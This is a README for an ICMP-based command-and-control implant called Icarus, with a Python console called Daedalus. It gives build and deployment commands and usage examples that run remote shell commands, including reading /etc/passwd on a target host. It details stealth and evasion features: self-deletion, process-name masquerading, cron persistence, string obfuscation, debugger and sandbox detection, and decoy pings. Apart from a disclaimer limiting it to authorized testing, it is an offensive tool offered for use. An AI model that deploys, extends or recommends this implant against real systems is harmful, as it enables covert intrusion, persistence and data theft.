
# Icarus — ICMP C2 Implant

**For authorized penetration testing only.**

---

## Overview

ICMP-based command & control implant. All communications are encrypted (AES-256-GCM, PBKDF2 600k iterations) and hidden inside ICMP Echo Request/Reply packets. No TCP, no UDP, no DNS — just ICMP.

Bidirectional shell: execute commands remotely, receive output back through encrypted ICMP Reply packets. 1:1 request/reply ratio, 56-byte standard ping payloads.

---

## Project Structure

```
implant/
  icarus.c          Single-file C implant (~1050 lines)
  Makefile           gcc build, strip, debug target

console/
  daedalus.py        Python ICMP C2 console (send commands, receive output)
```

---

## Build

### Implant (Linux, requires root to run)

```bash
cd implant
make            # builds + strips -> 26K binary
make debug      # builds with -g, no strip
```

Requires: `gcc`, `libssl-dev` (OpenSSL).

### Console (attacker machine)

```bash
pip install cryptography
```

---

## Usage

### Deploy implant

```bash
# Production: pipe key (no trace in shell history, ps, or auditd)
echo -n "mykey" | sudo ./icarus

# Production: interactive (prompts for key, no echo on screen)
sudo ./icarus

# Debug: foreground, prints to stderr
sudo ./icarus -d -k mykey
```

The key is never hardcoded — you choose it at launch. The implant daemonizes, self-deletes, renames its process, and persists via cron.

### Remote shell (from attacker)

```bash
# Execute a command and get output back
sudo python3 console/daedalus.py 192.168.1.10 -k mykey exec id
sudo python3 console/daedalus.py 192.168.1.10 -k mykey exec "cat /etc/passwd"
sudo python3 console/daedalus.py 192.168.1.10 -k mykey exec "ls -la /tmp"

# Sleep / wake
sudo python3 console/daedalus.py 192.168.1.10 -k mykey sleep
sudo python3 console/daedalus.py 192.168.1.10 -k mykey wake
```

Same key on both sides (`-k`). Wrong key = packet silently ignored.

---

## Protocol

All packets are 56-byte ICMP payloads (standard Linux ping size). Each contains a 12-byte encrypted frame: `[verb 1B][length 1B][data 10B]`, padded with random bytes before AES-256-GCM encryption.

| Flow | Description |
|------|-------------|
| Daedalus -> `E` chunks | Command data sent in 10-byte chunks |
| Daedalus -> `R` | Execute the assembled command |
| Daedalus -> `P` poll | Request next output chunk |
| Icarus <- `0x81` data | Output chunk (more follows) |
| Icarus <- `0x82` eof | Last output chunk |
| Icarus <- `0x83` idle | No data available |

Throughput: ~10 bytes/s at 1 request/second. Ghost-level stealth profile.

---

## Features

### Crypto
- AES-256-GCM encryption/decryption
- PBKDF2-SHA256 key derivation (600,000 iterations)
- Per-packet random salt + IV
- Key derived on the fly, wiped from memory after each packet

### Stealth
- Double-fork daemonization with setsid
- Process name masquerade (kworker/0:1, migration/0, ksoftirqd/0, etc.)
- Self-delete via /proc/self/exe + unlink
- Persistence: copies to hidden path + cron @reboot
- Decoy ICMP pings to public DNS (8.8.8.8, 1.1.1.1, 9.9.9.9)
- All sensitive strings XOR-encoded (invisible to `strings`)
- Kernel ICMP reply suppression (manual reply for all pings)
- 1:1 ICMP request/reply ratio (firewall/NAT transparent)

### Anti-Analysis
- TracerPid debugger detection
- ptrace(TRACEME) self-attach
- LD_PRELOAD hook detection
- Timing-based single-step detection
- Sandbox scoring: CPU count, RAM, disk, analysis tool processes (hashed, not cleartext)
- Periodic re-check in supervisor loop
- On debugger: wipe key + exit. On sandbox: go dormant.

### Decoy Code
- Offensive dummy functions behind opaque predicates (never execute)
- Fake PAM hijack, kernel memory read, netfilter hook, eBPF loader, SELinux patch
- Fake sysmond monitoring daemon cover story
- All decoy strings XOR-encoded

### Resilience
- Supervisor process (fork + waitpid + restart)
- Exponential backoff on failure (5s -> 300s max)
- Sleep/wake command support (dormant mode)

---

## Platforms

- **Linux**: full feature set (daemonize, persist, anti-analysis, decoy pings, bidirectional shell)
- **Windows**: basic support (hide console, ICMP listener, crypto)
- Portable IP/ICMP header structs (no BSD netinet dependency)

---

## Roadmap

| Phase | Description | Status |
|-------|-------------|--------|
| 1 | Clean rewrite, stealth, anti-analysis, decoy | Done |
| 2 | Bidirectional ICMP shell (chunked encrypted replies) | Done |
| 3 | ICMP steganography (DPI evasion, OS fingerprint mimicry) | Next |
| 4 | Daedalus TUI console + file transfer | Planned |
| 5 | Mesh, SOCKS proxy, ECDH key exchange, in-memory exec | Planned |

---

## Disclaimer

This tool is for authorized security testing and research only. Unauthorized use on systems you do not own or have explicit permission to test is illegal.

License: MIT (SkyM1raj 2025)
